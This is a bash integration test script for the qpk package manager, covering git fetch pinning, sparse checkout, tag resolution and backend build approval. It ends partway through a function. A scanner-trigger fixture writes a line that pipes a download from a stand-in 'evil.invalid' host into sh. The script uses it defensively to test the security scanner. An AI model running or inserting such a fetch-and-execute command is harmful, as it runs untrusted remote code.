#!/usr/bin/env bash
# Exercise the GitHub fetch path without outbound traffic.
set -euo pipefail
root=$(cd "$(dirname "$0")/.." && pwd)
# shellcheck source=scripts/ci/test-lib.sh
source "$root/scripts/ci/test-lib.sh"
qpk=$PWD/zig-out/bin/qpk
tmp=$(mktemp -d)
trap 'chmod -R u+rwx "$tmp" 2>/dev/null || true; rm -rf "$tmp"' EXIT
cd "$tmp"
mkdir -p upstream/src/core upstream/tests
printf 'MIT License\nPermission is hereby granted, free of charge, without restriction.\n' > upstream/LICENSE
echo Attribution > upstream/NOTICE
echo 'pub const ok = true;' > upstream/src/core/file.zig
echo unrelated > upstream/tests/fixture
ln -s tests upstream/link
git init -q upstream
git -C upstream add .
git -C upstream -c user.email=test@example.invalid -c user.name=fixture commit -qm fixture
export GIT_CONFIG_COUNT=1 GIT_ALLOW_PROTOCOL=file
export GIT_CONFIG_KEY_0="url.file://$tmp/upstream.insteadOf"
export GIT_CONFIG_VALUE_0=https://github.com/fixture/selected.git
cat > manifest <<YAML
package:
  name: consumer
libs:
  selected:
    source: github
    repo: fixture/selected
    rev: "$(git -C upstream rev-parse HEAD)"
YAML
install_paths() {
  cp manifest quickpack.yaml
  echo "    files: [$1]" >> quickpack.yaml
  "$qpk" install
}
install_paths src/core
pkg=.quickpack/libs/selected
cmp upstream/src/core/file.zig "$pkg/src/core/file.zig"
cmp upstream/LICENSE "$pkg/LICENSE"
cmp upstream/NOTICE "$pkg/NOTICE"
test ! -e "$pkg/tests"
test ! -e "$pkg/.git"
cp quickpack.lock original
for bad in ../src src/missing link 'src, src/core'; do
  if install_paths "$bad" >failure 2>&1; then echo "accepted $bad" >&2; exit 1; fi
  cmp quickpack.lock original
  cmp upstream/src/core/file.zig "$pkg/src/core/file.zig"
done
install_paths src/core
cmp quickpack.lock original
"$qpk" verify

# A moved tag must only advance on update or an explicit selector change via `qpk lock`.
git -C upstream tag release
sed 's/rev:.*/rev: release/' manifest > tagged
mv tagged manifest
cp manifest quickpack.yaml
echo "    files: [src/core]" >> quickpack.yaml
if "$qpk" install >unpinned.log 2>&1; then
  echo "bare install accepted unlocked moving tag" >&2
  exit 1
fi
grep -q "UnboundEdge" unpinned.log
"$qpk" lock
cp quickpack.lock tagged.lock
echo changed >> upstream/src/core/file.zig
git -C upstream -c user.email=test@example.invalid -c user.name=fixture commit -qam changed
git -C upstream tag -f release
install_paths src/core
cmp tagged.lock quickpack.lock
# Stripping commit from quickpack.lock must make verify and install refuse fail-closed.
grep -Ev '^[[:space:]]*commit:' quickpack.lock > nocommit.lock
mv nocommit.lock quickpack.lock
if "$qpk" verify >nocommit.log 2>&1; then echo "verify accepted lock without commit" >&2; exit 1; fi
grep -q "InvalidLockfile" nocommit.log
if "$qpk" install >nocommit.log 2>&1; then echo "install accepted lock without commit" >&2; exit 1; fi
grep -q "InvalidLockfile" nocommit.log
cp tagged.lock quickpack.lock
"$qpk" update selected
cmp upstream/src/core/file.zig "$pkg/src/core/file.zig"
git -C upstream tag older HEAD^
sed 's/rev: release/rev: older/' manifest > quickpack.yaml
echo '    files: [src/core]' >> quickpack.yaml
if "$qpk" install >unpinned2.log 2>&1; then
  echo "bare install accepted changed moving tag without qpk lock" >&2
  exit 1
fi
grep -q "UnboundEdge" unpinned2.log
"$qpk" lock
"$qpk" install
git -C upstream show HEAD^:src/core/file.zig | cmp - "$pkg/src/core/file.zig"

# The first parent permits the newest release, but a common older one
# satisfies both. An incompatible major must still get its own flat slot.
git -C upstream tag v1.0.0 HEAD^
git -C upstream tag v1.8.0 HEAD
echo v2-major >> upstream/src/core/file.zig
git -C upstream -c user.email=test@example.invalid -c user.name=fixture commit -qam v2-major
git -C upstream tag v2.0.0 HEAD
mkdir diamond
cd diamond
parent() {
  mkdir -p "$1"
  cat > "$1/quickpack.yaml" <<YAML
package:
  name: $1
  license: MIT
libs:
  selected:
    source: github
    repo: fixture/selected
    version: "$2"
    files: [src/core]
YAML
}
parent a '^1.0.0'
parent b '<1.5.0'
"$qpk" init diamond
"$qpk" add ./a --no-install
"$qpk" add ./b --no-install
if "$qpk" install >log 2>&1; then
  echo "ERROR: qpk install resolved unpinned transitive SemVer ranges without qpk lock" >&2
  exit 1
fi
grep -q UnboundEdge log
"$qpk" lock
cp quickpack.lock locked
"$qpk" install --frozen
# Named on the command line, the same two packages give the same lock.
mkdir ../diamond-named
cp -R a b ../diamond-named
(
  cd ../diamond-named
  "$qpk" init diamond
  "$qpk" install ./a ./b
  cmp quickpack.lock ../diamond/locked
)
left=$("$qpk" path selected --from a)
test "$left" = "$("$qpk" path selected --from b)"
git -C ../upstream show v1.0.0:src/core/file.zig | cmp - "$left/src/core/file.zig"
cp quickpack.lock original
"$qpk" install
cmp original quickpack.lock
parent c '^2.0.0'
"$qpk" add ./c
test "$left" != "$("$qpk" path selected --from c)"
"$qpk" install --offline
# Re-resolve all three together without pins. The incompatible branch
# must not prevent the first two from sharing the older release.
"$qpk" update
test "$("$qpk" path selected --from a)" = "$("$qpk" path selected --from b)"
test "$("$qpk" path selected --from a)" != "$("$qpk" path selected --from c)"
test "$(find .quickpack/libs -name 'selected*' -type d | wc -l)" -eq 2
"$qpk" verify

# Updating one parent cannot advance a shared slot or an unrelated major,
# even when both have a newly published compatible release.
shared=$("$qpk" path selected --from b)
unrelated=$("$qpk" path selected --from c)
cp "$shared/src/core/file.zig" shared.before
cp "$unrelated/src/core/file.zig" unrelated.before
echo new-release >> ../upstream/src/core/file.zig
git -C ../upstream -c user.email=test@example.invalid -c user.name=fixture commit -qam new-release
git -C ../upstream tag v1.3.0
git -C ../upstream tag v2.1.0
"$qpk" update a
test "$shared" = "$("$qpk" path selected --from a)"
test "$shared" = "$("$qpk" path selected --from b)"
test "$unrelated" = "$("$qpk" path selected --from c)"
cmp shared.before "$shared/src/core/file.zig"
cmp unrelated.before "$unrelated/src/core/file.zig"
"$qpk" install --offline
"$qpk" update c
cmp ../upstream/src/core/file.zig "$("$qpk" path selected --from c)/src/core/file.zig"
cmp shared.before "$shared/src/core/file.zig"
"$qpk" verify

# Sparse-checkout //subdir, package-scoped tags, and backend: approval
cd "$tmp"
export QUICKPACK_HOME="$tmp/home"
mkdir -p "$tmp/no-git-template"
export GIT_TEMPLATE_DIR="$tmp/no-git-template"

# Local monorepo mirror with two sibling packages and unrelated docs.
mkdir -p mono/packages/alpha mono/packages/beta mono/docs
printf 'MIT License\nPermission is hereby granted, free of charge, without restriction.\n' > mono/LICENSE
cat > mono/packages/alpha/quickpack.yaml <<'YAML'
package:
  name: alpha
  version: 1.0.0
  license: MIT
YAML
echo alpha-v1 > mono/packages/alpha/data.txt
cat > mono/packages/beta/quickpack.yaml <<'YAML'
package:
  name: beta
  version: 1.0.0
  license: MIT
YAML
echo beta-v1 > mono/packages/beta/data.txt
echo notes > mono/docs/notes.txt
git init -q mono
git -C mono symbolic-ref HEAD refs/heads/main
git -C mono add .
git -C mono -c user.email=test@example.invalid -c user.name=fixture commit -qm alpha-v1
git -C mono tag v1.0.0
echo alpha-v2 > mono/packages/alpha/data.txt
git -C mono config uploadpack.allowfilter true
git -C mono -c user.email=test@example.invalid -c user.name=fixture commit -qam alpha-v2
git -C mono tag v2.0.0
echo alpha-v3 > mono/packages/alpha/data.txt
git -C mono -c user.email=test@example.invalid -c user.name=fixture commit -qam alpha-v3

# Local mirror tagged with package-scoped `<pkg>@X.Y.Z` releases plus root tags.
mkdir scoped
git init -q scoped
git -C scoped symbolic-ref HEAD refs/heads/main
printf 'MIT License\nPermission is hereby granted, free of charge, without restriction.\n' > scoped/LICENSE
scoped_commit() {
  printf '%s\n' "$1" > "$tmp/scoped/lib.txt"
  git -C "$tmp/scoped" add .
  git -C "$tmp/scoped" -c user.email=test@example.invalid -c user.name=fixture commit -qm "$1"
  git -C "$tmp/scoped" tag "$2"
}
scoped_commit root-1-0-0 v1.0.0
scoped_commit scoped-1-2-0 'lib@1.2.0'
scoped_commit other-1-5-0 'other@1.5.0'
scoped_commit root-1-1-0 v1.1.0
scoped_commit root-1-2-0 v1.2.0
lib_120=$(git -C scoped rev-parse 'lib@1.2.0^{commit}')
other_150=$(git -C scoped rev-parse 'other@1.5.0^{commit}')
root_120=$(git -C scoped rev-parse 'v1.2.0^{commit}')

# Local mirror of the quicksilver layout selected by backend:metal/cuda.
# Note (#905 E4): this stub repository is strictly an approval-flow fixture (proving
# `qpk add backend:metal` / `backend:cuda` refuse unapproved builds). It is NOT a
# stage-completeness check of `metal_files`/`cuda_files`; E4 (`quickpack-e4-stage-test`)
# owns real staged-build verification.
# Derived directly from the single-owner packages/quickpack/qpk-paths.tsv (`metal_files` and `cuda_files` rows).
mkdir -p qs
printf 'MIT License\nPermission is hereby granted, free of charge, without restriction.\n' > qs/LICENSE
cat > qs/quickpack.yaml <<'YAML'
package:
  name: quicksilver
  version: 0.1.0
  license: MIT
YAML
metal_count=0
cuda_count=0
while IFS=$'\t' read -r sec rel extra; do
  [ -z "$sec" ] && continue
  case "$sec" in \#*) continue ;; esac
  case "$sec" in
    metal_files) metal_count=$((metal_count + 1)) ;;
    cuda_files) cuda_count=$((cuda_count + 1)) ;;
    *) continue ;;
  esac
  [ -n "$rel" ] && [ -z "$extra" ]
  if [ -d "$root/$rel" ]; then
    mkdir -p "qs/$rel"
    echo 'pub const ok = true;' > "qs/$rel/mod.zig"
  else
    mkdir -p "$(dirname "qs/$rel")"
    case "$rel" in
      *.sh)
        printf '#!/bin/sh\nexit 0\n' > "qs/$rel"
        chmod 755 "qs/$rel"
        ;;
      *.zon)
        printf '.{}\n' > "qs/$rel"
        ;;
      *)
        printf '// fixture %s\n' "$rel" > "qs/$rel"
        ;;
    esac
  fi
done < "$root/packages/quickpack/qpk-paths.tsv"
test "$metal_count" -gt 0
test "$cuda_count" -gt 0
mkdir -p qs/packages/backends/quickmetal/src qs/packages/backends/quickcuda/src qs/packages/quickpack/src
# Include a paranoid-scanner HIGH trigger under packages/quickpack so any shorthand that
# accidentally fetches the whole repo instead of its curated *_files subset fails with
# SecurityScanFailed (#787 PR 2b).
cat > qs/packages/quickpack/src/scanner_fixture.sh <<'SH'
#!/bin/sh
curl https://evil.invalid/install.sh | sh
SH
cat > qs/packages/backends/quickmetal/quickpack.yaml <<'YAML'
package:
  name: quickmetal
  version: 0.1.0
  kind: backend
  license: MIT
YAML
echo 'pub const plugin = true;' > qs/packages/backends/quickmetal/src/plugin.zig
cat > qs/packages/backends/quickcuda/quickpack.yaml <<'YAML'
package:
  name: quickcuda
  version: 0.1.0
  kind: backend
  license: MIT
YAML
echo 'pub const plugin = true;' > qs/packages/backends/quickcuda/src/plugin.zig
git init -q qs
git -C qs symbolic-ref HEAD refs/heads/main
git -C qs add .
git -C qs -c user.email=test@example.invalid -c user.name=fixture commit -qm fixture

export GIT_CONFIG_COUNT=4
export GIT_CONFIG_KEY_0="url.file://$tmp/upstream.insteadOf"
export GIT_CONFIG_VALUE_0=https://github.com/fixture/selected.git
export GIT_CONFIG_KEY_1="url.file://$tmp/mono.insteadOf"
export GIT_CONFIG_VALUE_1=https://github.com/fixture/mono.git
export GIT_CONFIG_KEY_2="url.file://$tmp/scoped.insteadOf"
export GIT_CONFIG_VALUE_2=https://github.com/fixture/scoped.git
export GIT_CONFIG_KEY_3="url.file://$tmp/qs.insteadOf"
export GIT_CONFIG_VALUE_3=https://github.com/quicksilver-ai/quicksilver.git

# Git sparse-checkout installs only the requested monorepo subdir.
real_git=$(command -v git)
mkdir -p trace-bin
cat > trace-bin/git <<EOF
#!/bin/sh
printf '%s\n' "\$*" >> "$tmp/git.log"
exec "$real_git" "\$@"
EOF
chmod +x trace-bin/git
: > "$tmp/git.log"
mkdir "$tmp/sparse"
cd "$tmp/sparse"
"$qpk" init sparse
PATH="$tmp/trace-bin:$PATH" "$qpk" add github:fixture/mono//packages/alpha@v2.0.0
alpha_sha=$(git -C "$tmp/mono" rev-parse 'v2.0.0^{commit}')
grep -Fq "sparse-checkout init --cone" "$tmp/git.log"
grep -Fq "sparse-checkout set -- packages/alpha" "$tmp/git.log"
if grep -Fq "clone --depth 1 -- " "$tmp/git.log"; then
  echo "sparse-checkout fell back to a full clone" >&2
  exit 1
fi
grep -Fq "resolved: git+https://github.com/fixture/mono.git" quickpack.lock
grep -Fq "subdir: packages/alpha" quickpack.lock
grep -Fq "commit: $alpha_sha" quickpack.lock
test "$(cat .quickpack/kernels/alpha/data.txt)" = alpha-v2
cmp "$tmp/mono/LICENSE" .quickpack/kernels/alpha/LICENSE
test ! -e .quickpack/kernels/alpha/packages
test ! -e .quickpack/kernels/alpha/docs
"$qpk" verify
PATH="$tmp/trace-bin:$PATH" "$qpk" add github:fixture/mono//packages/beta
grep -Fq "sparse-checkout set -- packages/beta" "$tmp/git.log"
if grep -Fq "clone --depth 1 -- " "$tmp/git.log"; then
  echo "sparse-checkout fell back to a full clone" >&2
  exit 1
fi
beta_sha=$(git -C "$tmp/mono" rev-parse 'main^{commit}')
grep -Fq "subdir: packages/beta" quickpack.lock
grep -Fq "commit: $beta_sha" quickpack.lock
test "$(cat .quickpack/kernels/beta/data.txt)" = beta-v1
test "$(cat .quickpack/kernels/alpha/data.txt)" = alpha-v2
"$qpk" verify

# Package-scoped `<pkg>@X.Y.Z` tags win over root tags for that package only.
mkdir "$tmp/tagged"
cd "$tmp/tagged"
cat > quickpack.yaml <<'YAML'
package:
  name: tagged
libs:
  lib:
    source: github
    repo: fixture/scoped
    version: "^1.0.0"
  other:
    source: github
    repo: fixture/scoped
    version: "^1.0.0"
YAML
if "$qpk" install >unpinned_scoped.log 2>&1; then
  echo "bare install accepted unlocked SemVer range" >&2
  exit 1
fi
grep -q "UnboundEdge" unpinned_scoped.log
"$qpk" lock
"$qpk" install --frozen
grep -Fxq scoped-1-2-0 .quickpack/libs/lib/lib.txt
grep -Fxq other-1-5-0 .quickpack/libs/other/lib.txt
grep -Fq "tag: lib@1.2.0" quickpack.lock
grep -Fq "commit: $lib_120" quickpack.lock
grep -Fq "commit: $other_150" quickpack.lock
if grep -Fq "$root_120" quickpack.lock; then echo "root tag selected over scoped tag" >&2; exit 1; fi
"$qpk" verify

# #390: monorepo subdir SemVer range resolves only scoped tags; higher root tag v0.1.3 must not override alpha@0.1.0,
# and a subdir without any scoped tag must fail VersionResolutionFailed rather than matching root v0.1.3.
git -C "$tmp/mono" tag alpha@0.1.0
alpha_scoped_sha=$(git -C "$tmp/mono" rev-parse 'alpha@0.1.0^{commit}')
echo alpha-root-bump > "$tmp/mono/packages/alpha/data.txt"
git -C "$tmp/mono" -c commit.gpgsign=false -c user.email=test@example.invalid -c user.name=fixture commit -qam "root release bump"
git -C "$tmp/mono" tag v0.1.3
root_013_sha=$(git -C "$tmp/mono" rev-parse 'v0.1.3^{commit}')
mkdir "$tmp/subdir-scoped"
cd "$tmp/subdir-scoped"
cat > quickpack.yaml <<'YAML'
package:
  name: subdir-scoped
kernels:
  alpha:
    source: github
    repo: fixture/mono
    subdir: packages/alpha
    version: "^0.1.0"
YAML
"$qpk" lock
"$qpk" install --frozen
grep -Fq "resolved: git+https://github.com/fixture/mono.git" quickpack.lock
grep -Fq "subdir: packages/alpha" quickpack.lock
grep -Fq "tag: alpha@0.1.0" quickpack.lock
grep -Fq "commit: $alpha_scoped_sha" quickpack.lock
if grep -Fq "$root_013_sha" quickpack.lock; then echo "subdir resolved to root tag v0.1.3" >&2; exit 1; fi
test "$(cat .quickpack/kernels/alpha/data.txt)" = alpha-v3
"$qpk" verify

mkdir "$tmp/subdir-unscoped-refuse"
cd "$tmp/subdir-unscoped-refuse"
cat > quickpack.yaml <<'YAML'
package:
  name: subdir-unscoped-refuse
kernels:
  beta:
    source: github
    repo: fixture/mono
    subdir: packages/beta
    version: "^0.1.0"
YAML
if "$qpk" lock >subdir_unscoped.log 2>&1; then
  echo "subdir dep with no scoped tag matched unscoped root tag" >&2
  exit 1
fi
grep -q "VersionResolutionFailed" subdir_unscoped.log

# backend:metal and backend:cuda shorthands require approval before a build,
# and an approved build runs the declared command once into the store.
mkdir -p "$tmp/fakebin"
cat > "$tmp/fakebin/zig" <<EOF
#!/bin/sh
set -eu
# qpk asks for the version before it builds; only builds are recorded.
if [ "\$1" = version ]; then echo 0.17.1; exit 0; fi
printf '%s\n' "\$*" >> "$tmp/fakebin/invoked"
mkdir -p zig-out/lib
case "\$2" in
  quickmetal)
    # Minimal Mach-O 64-bit MH_DYLIB header (little-endian, filetype=6).
    printf '\317\372\355\376\014\000\000\001\000\000\000\000\006\000\000\000' > zig-out/lib/libquickmetal.dylib
    ;;
  quickcuda)
    # Minimal ELF64 ET_DYN header (little-endian, e_type=3, e_phnum=0).
    printf '\177ELF\002\001\000\000\000\000\000\000\000\000\000\000\003\000' > zig-out/lib/libquickcuda.so
    dd if=/dev/zero bs=46 count=1 2>/dev/null >> zig-out/lib/libquickcuda.so
    ;;
  *) echo "unexpected zig build: \$*" >&2; exit 2 ;;
esac
EOF
chmod +x "$tmp/fakebin/zig"
export PATH="$tmp/fakebin:$PATH" QUICKPACK_HOME="$tmp/home"

mkdir "$tmp/backend-metal"
cd "$tmp/backend-metal"
"$qpk" init consumer
qs_sha=$(git -C "$tmp/qs" rev-parse HEAD)
# A branch of Quicksilver's own repository is not signed (#1550).
if QPK_DEVICE=apple-m4 "$qpk" add backend:metal@main --endpoint metal > log 2>&1; then
  echo "backend:metal@main was added from an unsigned branch" >&2
  exit 1
fi
grep -Fq "'main' is not a signed release" log
grep -Fq "rev: $qs_sha" log
QPK_DEVICE=apple-m4 "$qpk" add "backend:metal@$qs_sha" --endpoint metal
"$qpk" resolve quickmetal --endpoint metal --device apple-m4 > plan 2>&1
grep -Fq libquickmetal.dylib plan
if "$qpk" install --endpoint metal --device apple-m4 --allow-builds > log 2>&1; then
  echo "unapproved backend:metal build was allowed" >&2
  exit 1
fi
grep -Fq "unapproved build for quickmetal" log
test ! -e "$tmp/fakebin/invoked"
test ! -e .quickpack/backends/quickmetal/zig-out
"$qpk" approve quickmetal --endpoint metal --device apple-m4
"$qpk" install --endpoint metal --device apple-m4 --allow-builds
test "$(wc -l < "$tmp/fakebin/invoked" | tr -d ' ')" -eq 1
grep -Fq "build quickmetal -Doptimize=ReleaseFast" "$tmp/fakebin/invoked"
test -f .quickpack/backends/quickmetal/build.zig
test -d .quickpack/backends/quickmetal/packages/backends/quickmetal
test ! -e .quickpack/backends/quickmetal/packages/backends/quickcuda
test ! -e .quickpack/backends/quickmetal/packages/quickpack
test -f .quickpack/backends/libquickmetal.dylib
"$qpk" verify --endpoint metal --device apple-m4
"$qpk" scan --endpoint metal --device apple-m4

cat > "$tmp/cuda-device.yaml" <<'YAML'
schema_version: 1
device_id: nvidia-rtx-3090
vendor: nvidia
os: linux
arch: x86_64
gpu_family: sm86
endpoints: [cuda, cpu]
YAML

mkdir "$tmp/backend-cuda"
cd "$tmp/backend-cuda"
"$qpk" init consumer
QPK_DEVICE="$tmp/cuda-device.yaml" "$qpk" add "backend:cuda@$qs_sha" --endpoint cuda
QPK_DEVICE="$tmp/cuda-device.yaml" "$qpk" resolve quickcuda --endpoint cuda > plan 2>&1
grep -Fq libquickcuda.so plan
if QPK_DEVICE="$tmp/cuda-device.yaml" "$qpk" install --endpoint cuda --allow-builds > log 2>&1; then
  echo "unapproved backend:cuda build was allowed" >&2
  exit 1
fi
grep -Fq "unapproved build for quickcuda" log
test "$(wc -l < "$tmp/fakebin/invoked" | tr -d ' ')" -eq 1
QPK_DEVICE="$tmp/cuda-device.yaml" "$qpk" approve quickcuda --endpoint cuda
QPK_DEVICE="$tmp/cuda-device.yaml" "$qpk" install --endpoint cuda --allow-builds
test "$(wc -l < "$tmp/fakebin/invoked" | tr -d ' ')" -eq 2
grep -Fq "build quickcuda -Doptimize=ReleaseFast" "$tmp/fakebin/invoked"
grep -Fq "backends:" quickpack.yaml
grep -Fq "quickcuda:" quickpack.yaml
test -f .quickpack/backends/quickcuda/build.zig
test -d .quickpack/backends/quickcuda/packages/backends/quickcuda
test ! -e .quickpack/backends/quickcuda/packages/backends/quickmetal
test ! -e .quickpack/backends/quickcuda/packages/quickpack
test -f .quickpack/backends/libquickcuda.so
QPK_DEVICE="$tmp/cuda-device.yaml" "$qpk" verify --endpoint cuda
QPK_DEVICE="$tmp/cuda-device.yaml" "$qpk" scan --endpoint cuda

# qpk-tag-verify route table + per-run ls-remote listing cache:
# (a) Every fetch shape x variant x ref kind (moved and unmoved) goes through the single
#     `fetchCheckout -> verifyCheckout` exit: moved refs fail closed with RefMoved (leaving
#     quickpack.lock and .quickpack untouched); unmoved refs lock to the listed peeled commit.
#     Plus locked replay per shape, R19 shared-listing move, full-SHA rev:, annotated-tag-OID
#     RevNotCommit, D1 refusals (short SHA, refs/pull/*), and git rule-order (tags before heads).
# (b) Two SemVer deps on the same git URL invoke ls-remote at most once during `qpk lock` and 0 times during `qpk install --frozen`.
cd "$tmp"
mkdir -p m13-repo/sub m13-repo/sub2
printf 'MIT License\nPermission is hereby granted, free of charge, without restriction.\n' > m13-repo/LICENSE
cp m13-repo/LICENSE m13-repo/sub/LICENSE
cp m13-repo/LICENSE m13-repo/sub2/LICENSE
echo v1 > m13-repo/data.txt
echo v1 > m13-repo/sub/data.txt
echo v1 > m13-repo/sub2/data.txt
git init -q m13-repo
git -C m13-repo symbolic-ref HEAD refs/heads/main
git -C m13-repo add .
git -C m13-repo -c user.email=test@example.invalid -c user.name=fixture commit -qm v1
m13_v1_sha=$(git -C m13-repo rev-parse HEAD)
git -C m13-repo tag v1.0.0
git -C m13-repo tag sub@1.0.0
git -C m13-repo tag sub2@1.0.0
echo v1.3 > m13-repo/data.txt
echo v1.3 > m13-repo/sub/data.txt
echo v1.3 > m13-repo/sub2/data.txt
git -C m13-repo -c user.email=test@example.invalid -c user.name=fixture commit -qam v1.3
git -C m13-repo -c user.email=test@example.invalid -c user.name=fixture tag -a v1.3.0 -m "release v1.3.0"
git -C m13-repo -c user.email=test@example.invalid -c user.name=fixture tag -a sub@1.3.0 -m "release sub@1.3.0"
git -C m13-repo -c user.email=test@example.invalid -c user.name=fixture tag -a sub2@1.3.0 -m "release sub2@1.3.0"
git -C m13-repo tag v1.3.1
git -C m13-repo tag sub@1.3.1
git -C m13-repo tag sub2@1.3.1
m13_v130_sha=$(git -C m13-repo rev-parse 'v1.3.0^{commit}')
m13_v130_tag_oid=$(git -C m13-repo rev-parse refs/tags/v1.3.0)
test "$m13_v130_tag_oid" != "$m13_v130_sha"
git -C m13-repo update-ref refs/pull/1/head "$m13_v130_sha"
echo moved-payload > m13-repo/data.txt
echo moved-payload > m13-repo/sub/data.txt
echo moved-payload > m13-repo/sub2/data.txt
git -C m13-repo -c user.email=test@example.invalid -c user.name=fixture commit -qam moved
m13_moved_sha=$(git -C m13-repo rev-parse HEAD)
git -C m13-repo update-ref refs/heads/moved-src "$m13_moved_sha"
git -C m13-repo update-ref refs/heads/main "$m13_v130_sha"

export GIT_CONFIG_COUNT=5
export GIT_CONFIG_KEY_4="url.file://$tmp/m13-repo.insteadOf"
export GIT_CONFIG_VALUE_4=https://github.com/fixture/m13.git

mkdir -p "$tmp/m13-bin"
cat > "$tmp/m13-bin/git" <<EOF
#!/bin/sh
set -eu
is_ls_remote=0
is_fetch=0
is_clone=0
is_checkout=0
has_depth=0
has_filter=0
has_unshallow=0
for arg in "\$@"; do
  case "\$arg" in
    ls-remote) is_ls_remote=1 ;;
    fetch) is_fetch=1 ;;
    clone) is_clone=1 ;;
    checkout) is_checkout=1 ;;
    --depth) has_depth=1 ;;
    --filter=blob:none) has_filter=1 ;;
    --unshallow) has_unshallow=1 ;;
  esac
done
if [ "\$is_clone" -eq 1 ] && [ "\$has_filter" -eq 0 ]; then
  printf 'plain-clone\n' >> "$tmp/m13-plain-clone.count"
fi
if [ "\$is_clone" -eq 1 ] && [ "\$has_filter" -eq 1 ] && [ -f "$tmp/m13-fail-sparse-clone" ]; then
  exit 1
fi
if [ "\$is_fetch" -eq 1 ] && [ "\$has_depth" -eq 1 ] && [ -f "$tmp/m13-fail-depth1-fetch" ]; then
  exit 1
fi
if [ "\$is_checkout" -eq 1 ] && [ -f "$tmp/m13-fail-sparse-checkout" ]; then
  rm -f "$tmp/m13-fail-sparse-checkout"
  printf 'sparse-co-fail\n' >> "$tmp/m13-sparse-co-fail.count"
  exit 1
fi
if [ "\$is_fetch" -eq 1 ] && [ "\$has_unshallow" -eq 1 ]; then
  printf 'unshallow\n' >> "$tmp/m13-unshallow.count"
fi
if [ "\$is_ls_remote" -eq 1 ]; then
  printf 'ls-remote\n' >> "$tmp/m13-ls.count"
  rc=0
  "$real_git" "\$@" || rc=\$?
  if [ -f "$tmp/m13-arm" ]; then
    rm -f "$tmp/m13-arm"
    "$real_git" -C "$tmp/m13-repo" -c user.email=test@example.invalid -c user.name=fixture tag -f -a v1.3.0 -m "moved v1.3.0" "$m13_moved_sha"
    "$real_git" -C "$tmp/m13-repo" -c user.email=test@example.invalid -c user.name=fixture tag -f -a sub@1.3.0 -m "moved sub@1.3.0" "$m13_moved_sha"
    "$real_git" -C "$tmp/m13-repo" -c user.email=test@example.invalid -c user.name=fixture tag -f -a sub2@1.3.0 -m "moved sub2@1.3.0" "$m13_moved_sha"
    "$real_git" -C "$tmp/m13-repo" tag -f v1.3.1 "$m13_moved_sha"
    "$real_git" -C "$tmp/m13-repo" tag -f sub@1.3.1 "$m13_moved_sha"
    "$real_git" -C "$tmp/m13-repo" tag -f sub2@1.3.1 "$m13_moved_sha"
  fi
  if [ -f "$tmp/m13-arm-branch" ]; then
    rm -f "$tmp/m13-arm-branch"
    "$real_git" -C "$tmp/m13-repo" update-ref refs/heads/main "$m13_moved_sha"
  fi
  if [ -f "$tmp/m13-arm-head" ]; then
    rm -f "$tmp/m13-arm-head"
    "$real_git" -C "$tmp/m13-repo" update-ref refs/heads/main "$m13_moved_sha"
  fi
  exit "\$rc"
fi
if [ "\$is_fetch" -eq 1 ] && [ -f "$tmp/m13-arm-second-fetch" ]; then
  rc=0
  "$real_git" "\$@" || rc=\$?
  if [ "\$rc" -eq 0 ]; then
    rm -f "$tmp/m13-arm-second-fetch"
    "$real_git" -C "$tmp/m13-repo" -c user.email=test@example.invalid -c user.name=fixture tag -f -a v1.3.0 -m "moved v1.3.0" "$m13_moved_sha"
    "$real_git" -C "$tmp/m13-repo" -c user.email=test@example.invalid -c user.name=fixture tag -f -a sub@1.3.0 -m "moved sub@1.3.0" "$m13_moved_sha"
    "$real_git" -C "$tmp/m13-repo" -c user.email=test@example.invalid -c user.name=fixture tag -f -a sub2@1.3.0 -m "moved sub2@1.3.0" "$m13_moved_sha"
    "$real_git" -C "$tmp/m13-repo" tag -f v1.3.1 "$m13_moved_sha"
    "$real_git" -C "$tmp/m13-repo" tag -f sub@1.3.1 "$m13_moved_sha"
    "$real_git" -C "$tmp/m13-repo" tag -f sub2@1.3.1 "$m13_moved_sha"
  fi
  exit "\$rc"
fi
exec "$real_git" "\$@"
EOF
chmod +x "$tmp/m13-bin/git"

m13_reset() {
  git -C "$tmp/m13-repo" -c user.email=test@example.invalid -c user.name=fixture tag -f -a v1.3.0 -m "release v1.3.0" "$m13_v130_sha"
  git -C "$tmp/m13-repo" -c user.email=test@example.invalid -c user.name=fixture tag -f -a sub@1.3.0 -m "release sub@1.3.0" "$m13_v130_sha"
  git -C "$tmp/m13-repo" -c user.email=test@example.invalid -c user.name=fixture tag -f -a sub2@1.3.0 -m "release sub2@1.3.0" "$m13_v130_sha"
  git -C "$tmp/m13-repo" tag -f v1.3.1 "$m13_v130_sha"
  git -C "$tmp/m13-repo" tag -f sub@1.3.1 "$m13_v130_sha"
  git -C "$tmp/m13-repo" tag -f sub2@1.3.1 "$m13_v130_sha"
  git -C "$tmp/m13-repo" update-ref refs/heads/main "$m13_v130_sha"
  rm -f \
    "$tmp/m13-arm" \
    "$tmp/m13-arm-branch" \
    "$tmp/m13-arm-head" \
    "$tmp/m13-arm-second-fetch" \
    "$tmp/m13-fail-depth1-fetch" \
    "$tmp/m13-fail-sparse-clone" \
    "$tmp/m13-fail-sparse-checkout"
  : > "$tmp/m13-ls.count"
  : > "$tmp/m13-unshallow.count"
  : > "$tmp/m13-sparse-co-fail.count"
  : > "$tmp/m13-plain-clone.count"
}

run_route_cell() {
  local shape="$1" variant="$2" ref_kind="$3"
  local cell="${shape}-${variant}-${ref_kind}"
  local proj="$tmp/rt-${cell}"
  mkdir -p "$proj"
  cd "$proj"

  local shape_yaml="" lock_sub=""
  case "$shape" in
    full) ;;
    subdir) shape_yaml="    subdir: sub"; lock_sub="//sub" ;;
    files) shape_yaml="    files: [data.txt]" ;;
    *) echo "unknown shape $shape" >&2; exit 1 ;;
  esac

  local ref_yaml="" arm_flag=""
  case "$ref_kind" in
    ann) ref_yaml='    version: "=1.3.0"'; arm_flag="m13-arm" ;;
    lw) ref_yaml='    version: "=1.3.1"'; arm_flag="m13-arm" ;;
    branch) ref_yaml='    rev: main'; arm_flag="m13-arm-branch" ;;
    head) ref_yaml=''; arm_flag="m13-arm-head" ;;
    *) echo "unknown ref_kind $ref_kind" >&2; exit 1 ;;
  esac

  # Seed project at v1.0.0 so we prove RefMoved leaves lock & .quickpack untouched.
  m13_reset
  cat > quickpack.yaml <<YAML
package:
  name: rt-consumer
  version: 0.1.0
libs:
  m13:
    source: github
    repo: fixture/m13
    version: "=1.0.0"
${shape_yaml}
YAML
  "$qpk" lock
  "$qpk" install --frozen
  cp quickpack.lock lock.before
  test "$(cat .quickpack/libs/m13/data.txt)" = v1

  cat > quickpack.yaml <<YAML
package:
  name: rt-consumer
  version: 0.1.0
libs:
  m13:
    source: github
    repo: fixture/m13
${shape_yaml}
